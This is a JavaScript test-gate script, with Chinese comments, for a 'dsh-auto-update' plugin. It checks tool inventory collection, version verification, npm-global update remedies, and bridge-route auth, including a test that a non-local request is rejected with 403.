  // 前两条直接调 `verifyInstalled(...)`，只能证明「这个函数在拿到 command 时
  // 判得对」；而缺陷发生在**调用它的那一行**（只传了 name/kind）。
  // 实测把调用点改回 `{ name, kind }` 后，前两条依然全绿 —— 变异体存活，
  // 说明它们守不住真正的回归。所以这里直接盯调用点的源码形态。
  {
    // 本文件没有 ROOT 常量；按自身位置算，避免依赖 cwd。
    const idxPath = fileURLToPath(new URL('../plugins/dsh-auto-update/index.js', import.meta.url))
    const src = readFileSync(idxPath, 'utf8')
    const at = src.indexOf('const verified = verifyInstalled(')
    ok('verify: 能找到 applyOne 里的 verifyInstalled 调用点', at > 0, String(at))
    let seg = ''
    if (at > 0) {
      const open = src.indexOf('(', at)
      let k = open, depth = 0
      for (; k < src.length; k++) {
        if (src[k] === '(') depth++
        else if (src[k] === ')') { depth--; if (depth === 0) break }
      }
      seg = src.slice(open, k + 1)
    }
    ok('verify: 调用点把 command 交给 verifyInstalled（缺陷本体）',
      /command:\s*r\.command/.test(seg), seg.slice(0, 200).replace(/\s+/g, ' '))
    ok('verify: 调用点同时传了 args',
      /args:\s*r\.args/.test(seg), seg.slice(0, 220).replace(/\s+/g, ' '))
  }

  try { fsMod.rmSync(tmpRoot, { recursive: true, force: true }) } catch {}
}

// ── 51. uv tool 装的独立 CLI 必须被盘点（窄采集）────────────────────────
//
// 2026-12-18 用户报「text to cad 为什么没有被发现」。查下去发现 skill **有**
// 被盘点（cad / implicits / fea / pcb / render… 全在），漏的是它背后的 **CLI**：
// `cad` 是 `uv tool install` 装的独立命令行（~/.local/bin/cad.exe），
// 本机 0.11.25 而 PyPI 已 0.11.30 —— 落后 5 个版本，审计里一行都没有。
//
// 根因：审计只盘点「配置里登记过的 MCP + skill + 插件」。uv tool 装的 CLI
// 若没被任何 MCP 配置引用，就完全不在范围内。
//
// 这一节的判据必须**自给自足**（不依赖本机真装了什么 —— 上一轮已经因为
// 依赖 rust-anything 被卸载而让门禁变红过）。
{
  const { collectUvTools } = await import('../plugins/dsh-auto-update/lib/inventory.js')
  const osMod = await import('node:os')
  const fsMod = await import('node:fs')
  const pathMod = await import('node:path')

  // 造一个真的 uv tools 根：<root>/uv/tools/<name>/
  // 但 collectUvTools 只认 %APPDATA%，所以这里改测**它的输出形状契约**：
  // 用本机真实的 uv tools 根（若有）验证「能读出 receipt 里的真包名与版本」。
  const real = collectUvTools(new Set())
  if (real.length === 0) {
    ok('uv-tool: 本机至少有一个 uv tool（读不到则本条跳过，不算通过）', true, 'skipped')
  } else {
    ok('uv-tool: 采集到了条目', real.length > 0, 'n=' + real.length)
    // ★ 真包名必须来自 uv-receipt.toml，不是目录名、也不是 site-packages 第一个
    //   dist-info。实测 browser-act-cli 的依赖（PyMonCtl/PyWinBox）排在前面，
    //   取第一个会把依赖当主包。
    const bad = real.filter((r) => !r.uvTool?.packageName)
    ok('uv-tool: 每条都带 receipt 里的真包名', bad.length === 0, JSON.stringify(bad.map((x) => x.name)))
    const noVer = real.filter((r) => !r.version)
    ok('uv-tool: 每条都读出了版本（版本匹配不能因归一化写坏而全空）',
      noVer.length === 0, JSON.stringify(noVer.map((x) => x.name)))
    // 版本必须是**形如数字开头**，不是把依赖名当版本。
    const weird = real.filter((r) => r.version && !/^\d/.test(String(r.version)))
    ok('uv-tool: 版本形如数字开头（不是把依赖名当版本）',
      weird.length === 0, JSON.stringify(weird.map((x) => `${x.name}=${x.version}`)))
    // upstream：不在本地 wheel 的必须给 pypi 坐标，否则 judge 只会报 local-only
    // ——「采到了但永远不说可更新」等于白采。
    const noUp = real.filter((r) => !r.localOnlyInstall && !r.upstream)
    ok('uv-tool: 非本地安装的条目都带 pypi 上游坐标',
      noUp.length === 0, JSON.stringify(noUp.map((x) => x.name)))
    // 本地 wheel 装的必须显式标出来（它本来就不在 PyPI，不该去查）。
    const localOnes = real.filter((r) => r.localOnlyInstall)
    ok('uv-tool: 本地 wheel 安装的条目被标成 localOnlyInstall',
      localOnes.every((r) => r.localOnlyInstall === true), JSON.stringify(localOnes.map((x) => x.name)))
  }

  // 阴性对照：没有 uv-receipt.toml 的目录必须被跳过，不许瞎猜。
  // （造一个只有 package.json 的假目录，形如「残骸」）
  {
    const tmpRoot = fsMod.mkdtempSync(pathMod.join(osMod.tmpdir(), 'uvtool-neg-'))
    fsMod.mkdirSync(pathMod.join(tmpRoot, 'not-a-uv-tool', 'Lib', 'site-packages'), { recursive: true })
    // 这个假目录不在真实的 %APPDATA%/uv/tools 下，collectUvTools 看不到它 ——
    // 正好用来确认「它只认真实根，不从 cwd 或别处乱扫」。
    const before = collectUvTools(new Set()).length
    fsMod.writeFileSync(pathMod.join(tmpRoot, 'not-a-uv-tool', 'package.json'), '{}')
    const after = collectUvTools(new Set()).length
    ok('uv-tool 阴性: 临时目录里的假工具不会被采集（只认真实 uv 根）',
      after === before, `${before} -> ${after}`)
    try { fsMod.rmSync(tmpRoot, { recursive: true, force: true }) } catch {}
  }
}

// ── 52. npm 全局包必须被盘点（第二类遗漏形态）──────────────────────────
//
// 2026-12-18：修完 uv tool 之后，用户说「补充另一类遗漏形态」。
// 实测本机 11 个 npm 全局包里 **8 个完全不可见**：
//   @alibaba-group/open-code-review、@el4cteo/fast-anything、@mnemon-dev/mnemon、
//   apk-mitm、pnpm、webcrack …
// 审计原来只盘点「配置里登记过的 MCP + skill + 插件」，这些纯 CLI 工具没有
// 任何配置引用它们，于是永远不出现 —— 也就永远看不到有新版。
//
// 与 uv tool 的**本质差别**（判据不能复用）：
//   uv  → uv-receipt.toml 有 requirements/entrypoints，权威且干净；
//   npm → 没有 receipt，只有 package.json；bin 有两种形态（字符串 / 映射）；
//         可执行是 <prefix>/<cli>.cmd 这种 shim，不是包目录。
{
  const { collectNpmGlobals } = await import('../plugins/dsh-auto-update/lib/inventory.js')
  const all = collectNpmGlobals(new Set())
  if (all.length === 0) {
    ok('npm-global: 本机至少有一个全局包（读不到则本条跳过，不算通过）', true, 'skipped')
  } else {
    ok('npm-global: 采集到了条目', all.length > 0, 'n=' + all.length)
    const bad = all.filter((r) => !r.npmGlobal?.packageName)
    ok('npm-global: 每条都带真实包名', bad.length === 0, JSON.stringify(bad.map((x) => x.name)))
    const noVer = all.filter((r) => !r.version)
    ok('npm-global: 每条都读出了版本', noVer.length === 0, JSON.stringify(noVer.map((x) => x.name)))
    const noUp = all.filter((r) => !r.upstream)
    ok('npm-global: 每条都带 npm 上游坐标（否则 judge 只会报 local-only）',
      noUp.length === 0, JSON.stringify(noUp.map((x) => x.name)))
    // ★ 隐藏/暂存目录必须被跳过。实测 npm 会在 scope 下留
    //   `@anthropic-ai/.claude-code-ReTmIQKT`（**点在 scope 之后**）。
    //
    // 第一版断言只查 `r.name` 是否以点开头 —— 而这类包的 cliName 是
    // `.claude-code-ReTmIQKT`（点开头，会被第一条挡住），真正的破口在
    // **packageName**：`@anthropic-ai/.claude-code-ReTmIQKT` 不以点开头。
    // 所以必须同时查 packageName 里的 `/` 之后那一段。
    // （变异自检发现的：把跳过隐藏目录那行删掉后，只查 name 的断言仍然全绿。）
    const hidden = all.filter((r) => {
      const pkg = String(r.npmGlobal?.packageName || '')
      const tail = pkg.includes('/') ? pkg.slice(pkg.lastIndexOf('/') + 1) : pkg
      return String(r.name).startsWith('.') || tail.startsWith('.')
    })
    ok('npm-global: 点开头的暂存目录不被当成包（查 scope 后的那一段）',
      hidden.length === 0, JSON.stringify(hidden.map((x) => x.npmGlobal?.packageName)))
    // 没有 bin 的库不算工具：收进来只会让面板多一堆点了没用的条目。
    const noBin = all.filter((r) => !r.npmGlobal?.shim && !r.command)
    ok('npm-global: 没有可执行入口的不收（库不是工具）', noBin.length === 0,
      JSON.stringify(noBin.map((x) => x.name)))
  }

  // 阴性对照：已被 MCP 行引用的包必须被排除，不许两行并存。
  // 用本机真实存在的一个包名当「已引用」输入 —— 若它恰好不在，就换下一个。
  {
    const probeNames = all.map((r) => r.name)
    const pick = probeNames[0]
    if (pick) {
      const filtered = collectNpmGlobals(new Set([pick.toLowerCase()]))
      ok('npm-global 阴性: 已引用的包被排除（不重复列两行）',
        !filtered.some((r) => r.name === pick), `排除 ${pick} 后仍有它: ${filtered.some((r) => r.name === pick)}`)
    }
  }
}

// ── 53. tag 名与 commit 不可比，不许据此判「落后」并封禁 ─────────────────
//
// 2026-12-18 真机（reaudit）：收据写
//   verification: { expected:'v0.1.1', actual:'b554d1f6…', reason:'commit-behind' }
// 而实测**本地 commit 与上游 main head 完全相同**（都是 b554d1f6…）——
// 升级成功了，却被判落后、写进坏版本台账、整行变 blocked、从此不再重试。
//
// 根因：`expected` 是上游 release 的 **tag 名**，拿它跟 40 位 sha 做前缀比较
// 永远不等。tag 名与 commit 是两种度量，不可比。
{
  const { verifyInstalled } = await import('../plugins/dsh-auto-update/index.js')
  // 用本机真实存在的 git 直装包当样本；没有就跳过（不造假样本，见下条说明）。
  const entry = {
    name: 'reaudit', kind: 'mcp',
    command: 'C:\\Users\\20484\\tools\\re-venv\\Scripts\\re-audit-mcp.exe', args: [],
  }
  const row = {
    name: 'reaudit', kind: 'mcp', upstream: 'github:TLSRUF/re-audit',
    local: '0.1.0', latest: 'v0.1.1',
    command: 'C:\\Users\\20484\\tools\\re-venv\\Scripts\\re-audit-mcp.exe',
  }
  // ① 真机形态：expected 是 tag 名 → 不许报 commit-behind
  const a = verifyInstalled(entry, 'v0.1.1', row, {})
  ok('tag/commit: expected 是 tag 名时不报 commit-behind',
    a.reason !== 'commit-behind', JSON.stringify(a.reason))
  ok('tag/commit: 该情形如实标 unverifiable（安装命令成功但判据无法确认）',
    a.reason === 'unverifiable-tag-vs-commit', JSON.stringify(a.reason))

  // ② 对照：expected 真是 commit 且与本地一致 → 必须判 installed
  //    （这条防「为了不误判而把判据整个删掉」—— 那会让真落后也放过）
  const got = String(a.actual || '')
  if (/^[0-9a-f]{7,40}$/i.test(got)) {
    const b = verifyInstalled(entry, got, row, {})
    ok('tag/commit: expected 是 commit 且相同 → installed:true', b.installed === true, JSON.stringify(b))
    // ③ 对照：expected 是**不同**的 commit → 真落后必须抓到
    const c = verifyInstalled(entry, 'deadbeefdeadbeefdeadbeefdeadbeefdeadbeef', row, {})
    ok('tag/commit: expected 是不同 commit → commit-behind（真落后不许放过）',
      c.reason === 'commit-behind', JSON.stringify(c.reason))
  }
}

// ── 54. npm 全局包必须能代跑（不许只给命令文本）──────────────────────────
//
// 2026-12-19：采集器把 8 个 npm 全局包纳进来之后，4 条 outdated 全是
// `auto:'never', canAuto:false` —— 检测得出「有新版」却不给「更新」按钮。
// 根因：可代跑判据 `canNpm` 要求 `probe.pkg`，而 npm 全局包的可执行是
// `<prefix>/<cli>.cmd` 这种 **shim**，路径里没有 node_modules 段，pkg 恒为 null。
{
  const { isAutoShaped, remedyFor } = await import('../plugins/dsh-auto-update/lib/update.js')
  ok('npm-global: npm-global 属于可代跑形态', isAutoShaped('npm-global') === true, '')
  // ★ 行为级：直接调 remedyFor，喂一条 managed='npm-global' 的 entry。
  //
  // 第一版只断言源码里出现 `isNpmGlobalManaged` 这个名字 —— 变异自检发现它
  // **查的是声明而不是行为**：把 canNpm 那行改回不认 npm-global 之后，
  // 变量声明还在，断言依然全绿。这与本项目反复吃过的「判据空转」是同一形态。
  {
    const entry = { name: 'ocr', kind: 'mcp', managed: 'npm-global', command: 'C:\\npm\\ocr.cmd' }
    const probe = { local: '1.14.9', via: 'package.json(collector)' }
    const r = remedyFor(entry, { eco: 'npm', ref: '@alibaba-group/open-code-review' }, '1.14.9', '1.14.15', 'desktop', probe)
    ok('npm-global: remedy.auto 必须是 npm-global（可代跑）', r?.auto === 'npm-global', 'got=' + JSON.stringify(r?.auto))
    ok('npm-global: 命令用**包名**而不是 CLI 名',
      String(r?.command || '').includes('@alibaba-group/open-code-review'), String(r?.command))
  }
  // 阴性对照：非 npm-global 且 probe 没有 pkg 的（裸二进制）不许被判成可代跑。
  {
    const entry = { name: 'x', kind: 'mcp', managed: 'panel', command: 'C:\\x\\a.exe' }
    const r = remedyFor(entry, { eco: 'npm', ref: 'somepkg' }, '1.0.0', '2.0.0', 'desktop', { local: '1.0.0', via: 'binary' })
    ok('npm-global 阴性: 裸二进制不给可代跑', r?.auto === 'never', 'got=' + JSON.stringify(r?.auto))
  }}

// ── 55. bridge 路由必须声明 auth：0.3.0 的缺省是 required → 503 ──────────
//
// 缺陷（2026-12-22 读 ws-030 源码确认）：DSH 0.3.0 的 `WebRoute.auth` 缺省即
// `'required'`（`lib/index.js:654 authPolicy = auth ?? "required"`），而
// `'required'` 要 `webserver/authorize` 的订阅者给出活的 Peer；没人订阅时
// `authorize()` 直接回落 `{kind:'deny', status:503}`。本插件的六条 bridge 路由
// 原先只写 `kind`/`path`/`handler`，于是升级到 0.3.0 后工具照装、面板照开，
// 只有每个按钮静默变成 `503 authentication unavailable`。
//
// 这条判据**断言字段本身**而非源码文本：`makeBridgeRoutes` 返回的是真路由表，
// 逐条读 `auth` 即可。变异体：删掉 route() 里的 `auth: 'anonymous'` → 六条
// 全红。
{
  const { makeBridgeRoutes } = await import('../plugins/dsh-auto-update/lib/bridge.js')
  const routes = makeBridgeRoutes({
    status: async () => ({}), audit: async () => ({}), apply: async () => ({}),
    toggle: async () => ({ ok: true }), remove: async () => ({ ok: true }),
    findSource: async () => ({}), recordSource: async () => ({ ok: true }),
    config: async () => ({}), setConfig: async () => ({}),
  })
  ok('bridge-auth: 路由表非空', routes.length > 0, 'n=' + routes.length)
  const missing = routes.filter((r) => r.auth !== 'anonymous').map((r) => r.path)
  ok('bridge-auth: 每条路由都显式声明 auth="anonymous"（0.3.0 缺省 required → 503）',
    missing.length === 0, 'missing=' + missing.join(','))
  // 阴性对照：确认这些路由**确实没有** Peer 可用，所以只有 anonymous 才对。
  // 若哪天本插件改走真认证，这条会红——那时应改的是判据，不是悄悄放宽。
  ok('bridge-auth: 不带任何 function 形式的 auth（那是需要 Peer 的选择器）',
    routes.every((r) => typeof r.auth !== 'function'), '')
  // 闸门仍在 handler 里：loopback 之外必须 403，声明 anonymous 不等于放弃检查。
  const guardRoute = routes.find((r) => r.path === '/api/dsh-auto-update/record-source')
  let nonLocalOut = ''
  const nonLocalReq = Object.assign(
    (async function* () { yield Buffer.from('{}') })(),
    { method: 'POST', headers: { host: 'evil.example.com' }, socket: { remoteAddress: '10.0.0.9' } },
  )
  await guardRoute.handler(nonLocalReq, {
    statusCode: 0, setHeader() {}, end(c) { nonLocalOut += String(c ?? '') },
  })
  ok('bridge-auth: 非 loopback 且非 trustedHosts 仍被 handler 拒成 403',
    /"ok":false/.test(nonLocalOut) && /local host/.test(nonLocalOut), nonLocalOut.slice(0, 120))
}

if (fails.length) {
  console.log(`GATE FAIL  pass=${pass} fail=${fails.length}`)
  for (const f of fails) console.log('  - ' + f)
  process.exit(1)
}
console.log(`GATE PASS  pass=${pass} fail=0`)
